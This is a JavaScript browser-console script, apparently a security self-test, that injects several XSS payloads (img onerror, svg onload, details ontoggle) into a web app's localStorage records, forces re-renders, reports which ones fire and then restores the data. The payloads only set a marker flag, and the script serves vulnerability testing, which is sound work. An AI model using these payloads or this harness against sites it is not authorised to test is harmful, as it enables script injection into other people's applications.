// ============================================================
// SURAGRO v4 — Automated XSS Probe
// Run this in the browser console while on smcommodities.com
//
// This script injects XSS payloads into the app's data layer
// (localStorage) and then triggers re-renders to see if they fire.
// ============================================================

(async function xssProbe() {
    console.log("=== SURAGRO v4 XSS Probe ===\n");

    // Backup current data
    const backup = localStorage.getItem('suragro15');
    console.log("[*] Backed up current data (" + (backup?.length || 0) + " chars)");

    const xssPayloads = [
        '<img src=x onerror=window.__xss_fired=true>',
        '"><img src=x onerror=window.__xss_fired=true>',
        '<svg onload=window.__xss_fired=true>',
        '<details open ontoggle=window.__xss_fired=true>',
        "'-alert(1)-'",
    ];

    // Parse current DB or create minimal one
    let db;
    try {
        db = JSON.parse(backup) || {};
    } catch {
        db = {};
    }

    // Ensure collections exist
    db.compras = db.compras || [];
    db.ventas = db.ventas || [];
    db.contactos = db.contactos || [];

    const results = [];

    for (let i = 0; i < xssPayloads.length; i++) {
        const payload = xssPayloads[i];
        console.log(`\n[${i+1}/${xssPayloads.length}] Testing: ${payload.substring(0, 50)}...`);

        window.__xss_fired = false;

        // Inject into a fake contact record
        const testContact = {
            id: 'xss-test-' + i,
            nombre: payload,
            empresa: payload,
            email: 'test@test.com',
            telefono: payload,
            notas: payload,
        };

        // Inject into a fake purchase contract
        const testCompra = {
            id: 'xss-test-' + i,
            num: payload,
            proveedor: payload,
            producto: 'Soja',
            cantidad: 1000,
            precio: 450,
            moneda: 'USD',
            notas: payload,
        };

        // Save to DB
        db.contactos.push(testContact);
        db.compras.push(testCompra);
        localStorage.setItem('suragro15', JSON.stringify(db));

        // Try to trigger renders by navigating to relevant pages
        if (typeof nav === 'function') {
            try { nav('contactos'); } catch(e) {}
            await new Promise(r => setTimeout(r, 300));
            try { nav('compras'); } catch(e) {}
            await new Promise(r => setTimeout(r, 300));
        }

        // Check if XSS fired
        if (window.__xss_fired) {
            console.log(`  🔴 XSS FIRED with payload: ${payload}`);
            results.push({ payload, fired: true });
        } else {
            console.log(`  ✅ No execution detected`);
            results.push({ payload, fired: false });
        }

        // Clean up test records
        db.contactos = db.contactos.filter(c => c.id !== 'xss-test-' + i);
        db.compras = db.compras.filter(c => c.id !== 'xss-test-' + i);
    }

    // Restore original data
    if (backup) {
        localStorage.setItem('suragro15', backup);
    } else {
        localStorage.removeItem('suragro15');
    }

    console.log("\n=== RESULTS ===");
    console.table(results);

    const fired = results.filter(r => r.fired);
    if (fired.length > 0) {
        console.log(`\n🔴 ${fired.length} XSS VULNERABILITIES CONFIRMED`);
        console.log("Payloads that executed:");
        fired.forEach(r => console.log(`  - ${r.payload}`));
    } else {
        console.log("\n✅ No XSS execution detected via this automated test.");
        console.log("   Manual testing with Burp Suite is still recommended.");
    }

    console.log("\n[*] Original data restored.");
})();
